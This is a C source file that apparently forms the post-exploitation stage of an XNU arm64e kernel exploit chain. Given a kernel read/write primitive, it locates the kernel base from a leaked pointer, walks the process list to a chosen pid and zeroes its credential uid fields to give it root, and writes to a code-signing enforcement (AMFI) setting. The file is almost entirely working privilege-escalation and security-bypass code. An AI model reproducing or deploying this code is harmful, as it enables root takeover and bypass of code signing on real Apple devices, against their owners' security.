/* Chain.c — XNU arm64e tail. Pure logic; unit-testable against fake memory. */
#include "Chain.h"

#include <string.h>

#define MACHO_MAGIC_64 0xfeedfacfu

uint64_t ktext_base(const struct krw *k, uint64_t leak, unsigned max_pages) {
    if (!k || !k->read) return 0;
    uint64_t p = leak & ~(uint64_t)(KTEXT_PAGE - 1);
    for (unsigned i = 0; i < max_pages && p >= KTEXT_PAGE; i++, p -= KTEXT_PAGE) {
        uint32_t magic = 0;
        if (!k->read(k->ctx, p, &magic, sizeof magic)) continue;
        if (magic == MACHO_MAGIC_64) return p;
    }
    return 0;
}

bool root_creds(const struct krw *k, const struct offsets *o, uint64_t base,
                uint32_t pid, uint64_t *cred_out) {
    if (!k || !k->read || !k->write || !o) return false;
    uint64_t proc = 0;
    if (!k->read(k->ctx, base + o->allproc, &proc, sizeof proc)) return false;
    for (unsigned guard = 0; proc && guard < 8192; guard++) {
        uint32_t opid = 0;
        if (!k->read(k->ctx, proc + o->proc_pid, &opid, sizeof opid)) return false;
        if (opid == pid) {
            uint64_t cred = 0;
            if (!k->read(k->ctx, proc + o->proc_ucred, &cred, sizeof cred) || !cred)
                return false;
            uint32_t zero = 0;
            for (int i = 0; i < 8; i++)
                if (!k->write(k->ctx, cred + o->ucred_uid + (uint64_t)i * 4,
                              &zero, sizeof zero)) return false;
            if (cred_out) *cred_out = cred;
            return true;
        }
        uint64_t next = 0;
        if (!k->read(k->ctx, proc, &next, sizeof next)) return false;
        proc = next;
    }
    return false;
}

bool amfi_patch(const struct krw *k, const struct offsets *o, uint64_t base) {
    if (!k || !k->write || !o) return false;
    uint8_t one = 1;
    return k->write(k->ctx, base + o->cs_enforce, &one, sizeof one);
}
